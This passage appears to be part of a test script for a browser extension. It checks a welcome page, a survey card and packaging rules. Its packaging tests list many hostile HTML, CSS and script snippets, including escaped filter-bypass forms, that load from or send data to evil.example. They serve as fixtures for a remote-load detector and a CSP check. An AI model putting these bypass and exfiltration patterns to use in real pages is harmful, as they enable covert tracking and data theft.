  if (pending.includes('guard/try/')) console.log('  note: site/guard/try/index.html comes with WP-4 (not merged here yet)');
  check('the example cards are marked as examples', doc.root.all((n) => n.tagName === 'FIGURE').length === 3 && doc.root.all((n) => n.tagName === 'FIGCAPTION').every((c) => c.textContent === 'Example'));
  check('claims: no "protects", "blocks", "guarantee" (except "cannot guarantee")', !/protects|\bblocks?\b|guarantees/i.test(text.replace('cannot guarantee', '')));
  check('accessibility: lang, a skip link to main, one h1, every figure labelled', /<html lang="en">/.test(html) && doc.getElementById('main')?.tagName === 'MAIN' && doc.root.all((n) => n.tagName === 'H1').length === 1 && doc.root.all((n) => n.tagName === 'FIGURE').every((f) => f.getAttribute('aria-label')));

  globalThis.document = doc;
  await import(`${pathToFileURL(path.join(ext, 'welcome.js')).href}?run=chrome`);
  check('Chrome: the version line and the puzzle-piece pin text', doc.getElementById('version').textContent === `v${manifestVersion} · local · no account` && /puzzle-piece/.test(doc.getElementById('pinHow').textContent));
  const ffDoc = parseDocument(html);
  globalThis.document = ffDoc;
  const getURL = chrome.runtime.getURL;
  chrome.runtime.getURL = (p) => `moz-extension://4b2c/${p}`;
  await import(`${pathToFileURL(path.join(ext, 'welcome.js')).href}?run=firefox`);
  chrome.runtime.getURL = getURL;
  check('Firefox: the pin text says "Pin to Toolbar"', /Pin to Toolbar/.test(ffDoc.getElementById('pinHow').textContent));
}

/* ---------------- 6. survey card ---------------- */
console.log('6. survey card');
{
  for (const k of ['surveyDismissedVersion', 'newsSeenVersion']) delete store[k];
  manifestVersion = '0.4.2'; // has a "What's new" line
  await openPopup();
  check('first open: the card shows the survey link and this version\'s news', !$('survey').hidden && !$('surveyLink').hidden && !$('surveyNew').hidden);
  await $('surveyClose').fire('click');
  check('dismissed: hidden at once, stored', $('survey').hidden && store.surveyDismissedVersion === '0.4.2');
  await openPopup();
  check('reopened, same version: hidden', $('survey').hidden);
  manifestVersion = '0.4.9'; // a new version without news
  await openPopup();
  check('a new version: the survey is not asked again (shown once only)', $('survey').hidden);
  store.surveyDismissedVersion = '0.4.1'; delete store.newsSeenVersion;
  manifestVersion = '0.4.2';
  await openPopup();
  check('a version with news after the survey was dismissed: only the news line, no survey link', !$('survey').hidden && !$('surveyNew').hidden && $('surveyLink').hidden && $('surveyTitle').hidden);
  await $('surveyClose').fire('click');
  await openPopup();
  check('… once dismissed, the news line does not come back for that version', $('survey').hidden);
}

/* ---------------- 7. packaging ---------------- */
console.log('7. packaging');
{
  const pack = fs.readFileSync(path.join(ext, 'scripts', 'pack.mjs'), 'utf8');
  check('pack.mjs ships welcome.html/.css/.js and fonts/', ['welcome.html', 'welcome.css', 'welcome.js', "'fonts'"].every((s) => pack.includes(s)));
  for (const page of ['popup.html', 'welcome.html']) {
    const html = fs.readFileSync(path.join(ext, page), 'utf8');
    const refs = [...html.matchAll(/<(?:script|link)[^>]+(?:src|href)="([^"]+)"/g)].map((m) => m[1]);
    check(`${page} loads only packed local files (${refs.join(', ')})`, refs.every((r) => !/^(https?:)?\/\//.test(r) && fs.existsSync(path.join(ext, r))));
  }
  const { htmlRemote, cssRemote, pageScriptRemote } = await import('../scripts/remote-check.mjs');
  const hostile = {
    'rel before href (the Google Fonts snippet)': '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">',
    'href before rel': '<link href="https://fonts.googleapis.com/css2" rel="stylesheet">',
    'preconnect': '<link rel="preconnect" href="https://fonts.gstatic.com">',
    'protocol-relative script': '<script src="//cdn.example/x.js"></script>',
    'img': '<img src="https://evil.example/p.gif" alt="">',
    'img srcset (second candidate)': '<img src="a.png" srcset="a.png 1x, https://evil.example/b.png 2x">',
    'iframe': '<iframe src="https://evil.example/"></iframe>',
    'inline style url()': '<div style="background:url(https://evil.example/p.png)"></div>',
    'inline style, uppercase and quoted': '<div style=\'background: URL( "HTTPS://evil.example/p.png" )\'></div>',
    '<style>@import': '<style>@import url(https://evil.example/a.css);</style>',
    '<style> image-set': '<style>.x{background:image-set("https://evil.example/a.png" 1x)}</style>',
    'video poster': '<video poster="https://evil.example/p.jpg"></video>',
    'object data': '<object data="https://evil.example/x"></object>',
    'form action': '<form action="https://evil.example/collect"></form>',
    'meta refresh': '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
  };
  const missed = Object.entries(hostile).filter(([, h]) => !htmlRemote(h).length).map(([k]) => k);
  check(`the remote-load check catches every hostile page pattern (${Object.keys(hostile).length})`, !missed.length, missed.join('; '));
  check('… but not a plain link to another site or a local file', !htmlRemote('<a href="https://leeway.icu/" target="_blank">x</a><link rel="stylesheet" href="popup.css"><img src="icons/icon48.png">').length);
  const hostileCss = { 'url()': '.a{background:url(https://evil.example/a.png)}', 'url() uppercase, spaced': '.a{background:URL( "HTTPS://evil.example/a.png" )}', '@import': '@import "theme.css";', 'image-set': '.a{background:image-set("https://evil.example/a.png" 1x, "b.png" 2x)}', 'remote @font-face': '@font-face{font-family:x;src:url(//fonts.gstatic.com/x.woff2)}' };
  const missedCss = Object.entries(hostileCss).filter(([, c]) => !cssRemote(c).length).map(([k]) => k);
  check(`… every hostile stylesheet pattern (${Object.keys(hostileCss).length})`, !missedCss.length, missedCss.join('; '));
  const hostileJs = { fetch: 'fetch("https://evil.example/")', XMLHttpRequest: 'new XMLHttpRequest()', 'new Image': 'new Image().src = "https://evil.example/p"', '.src =': 'el.src = "https://evil.example/p"', sendBeacon: 'navigator.sendBeacon("https://evil.example/", "x")', WebSocket: 'new WebSocket("wss://evil.example/")', EventSource: 'new EventSource("/x")', 'import()': 'import("https://evil.example/m.js")' };
  const missedJs = Object.entries(hostileJs).filter(([, j]) => !pageScriptRemote(j).length).map(([k]) => k);
  check(`… and every network call in a page-side script (${Object.keys(hostileJs).length})`, !missedJs.length, missedJs.join('; '));
  // the review's round-2 bypasses (R2-S1): URL-parser and escape forms. The CSP meta tag below is what the browser enforces.
  const escaped = {
    'https: with no slashes': '<img src="https:e1.example/p.gif">',
    'an HTML entity in the scheme': '<img src="&#104;ttps://e2.example/p.gif">',
    'a tab in the scheme': '<img src="ht\ttps://e3.example/p.gif">',
    'backslashes for slashes': '<img src="https:\\\\e6.example/p.gif">',
    '&colon;': '<img src="https&colon;//e7.example/p.gif">',
    'a comment ending in --!>': '<!-- x --!><img src="https://e8.example/p.gif">',
    'iframe srcdoc': '<iframe srcdoc="&lt;img src=https://e9.example/p.gif&gt;"></iframe>',
  };
  const missedEsc = Object.entries(escaped).filter(([, h]) => !htmlRemote(h).length).map(([k]) => k);
  check(`… the escaped page forms from the review (${Object.keys(escaped).length})`, !missedEsc.length, missedEsc.join('; '));
  const escapedCss = { 'CSS escape in @import': '@\\69mport "https://e5.example/a.css";', 'CSS escape in url()': '.a{background:url(\\68ttps://e4.example/b.png)}' };
  const missedEscCss = Object.entries(escapedCss).filter(([, c]) => !cssRemote(c).length).map(([k]) => k);
  check(`… the escaped stylesheet forms (${Object.keys(escapedCss).length}), while url(#id) and a local font stay clean`, !missedEscCss.length && !cssRemote('.a{fill:url(#g)} @font-face{src:url(InstrumentSans.woff2)}').length, missedEscCss.join('; '));
  const escapedJs = { 'fetch.call': 'fetch.call(window, u)', 'fe + tch': 'window["fe" + "tch"](u)', '.href =': 'link.href = u', 'setAttribute src': "img.setAttribute('src', u)", 'Object.assign(img)': 'Object.assign(img, { src: u })', backgroundImage: 'el.style.backgroundImage = u', 'new Audio': 'new Audio(u)', 'new FontFace': 'new FontFace("x", u)' };
  const missedEscJs = Object.entries(escapedJs).filter(([, j]) => !pageScriptRemote(j).length).map(([k]) => k);
  check(`… the indirect script forms (${Object.keys(escapedJs).length})`, !missedEscJs.length, missedEscJs.join('; '));
  const { PAGE_CSP, pageCsp } = await import('../scripts/remote-check.mjs');
  const EXPECTED_CSP = "default-src 'self'; connect-src 'none'; img-src 'self' data:; style-src 'self'; font-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'";
  for (const page of ['popup.html', 'welcome.html']) {
    const html = fs.readFileSync(path.join(ext, page), 'utf8');
    const csp = pageCsp(html);
    check(`${page} carries exactly one CSP meta tag, exactly "${EXPECTED_CSP}", before anything that loads`, PAGE_CSP === EXPECTED_CSP && csp.length === 1 && csp[0] === EXPECTED_CSP
      && html.indexOf('http-equiv="Content-Security-Policy"') < html.search(/<(?:link|script|style|img)\b/i), JSON.stringify(csp));
  }
  check('pack.mjs refuses a page without the exact CSP', /pageCsp\(/.test(pack) && /PAGE_CSP/.test(pack));
  check('the real pages, stylesheets and page-side scripts are clean', !htmlRemote(fs.readFileSync(path.join(ext, 'popup.html'), 'utf8')).length && !htmlRemote(fs.readFileSync(path.join(ext, 'welcome.html'), 'utf8')).length
    && ['popup.css', 'welcome.css', 'fonts/fonts.css'].every((f) => !cssRemote(fs.readFileSync(path.join(ext, f), 'utf8')).length)
    && ['popup.js', 'welcome.js', 'lib/check-hint.js', 'lib/check-input.js'].every((f) => !pageScriptRemote(fs.readFileSync(path.join(ext, f), 'utf8')).length));
  check('pack.mjs runs these checks', /htmlRemote\(/.test(pack) && /cssRemote\(/.test(pack) && /pageScriptRemote\(/.test(pack));
  const css = ['popup.css', 'welcome.css', 'fonts/fonts.css'].map((f) => fs.readFileSync(path.join(ext, f), 'utf8')).join('\n');
  check('no remote fonts or imports in the stylesheets', !/url\(\s*["']?(https?:)?\/\//.test(css) && !/@import/.test(css));
  check('the bundled fonts carry their licence', fs.existsSync(path.join(ext, 'fonts', 'OFL-instrument-sans.txt')) && fs.existsSync(path.join(ext, 'fonts', 'OFL-jetbrains-mono.txt')));
  const m = JSON.parse(fs.readFileSync(path.join(ext, 'manifest.json'), 'utf8'));
  check('the manifest asks for no new permission (storage, contextMenus, activeTab)', JSON.stringify(m.permissions) === '["storage","contextMenus","activeTab"]' && m.host_permissions.length === 5);
  for (const f of ['popup.js', 'welcome.js', 'lib/address-check.js', 'lib/check-hint.js']) check(`${f} writes no raw HTML`, !/\.innerHTML\s*=|insertAdjacentHTML|document\.write\s*\(/.test(fs.readFileSync(path.join(ext, f), 'utf8')));
}

console.log(`\n${failed ? `${failed} FAILED` : 'all passed'} (${passed} passed)`);
process.exit(failed ? 1 : 0);
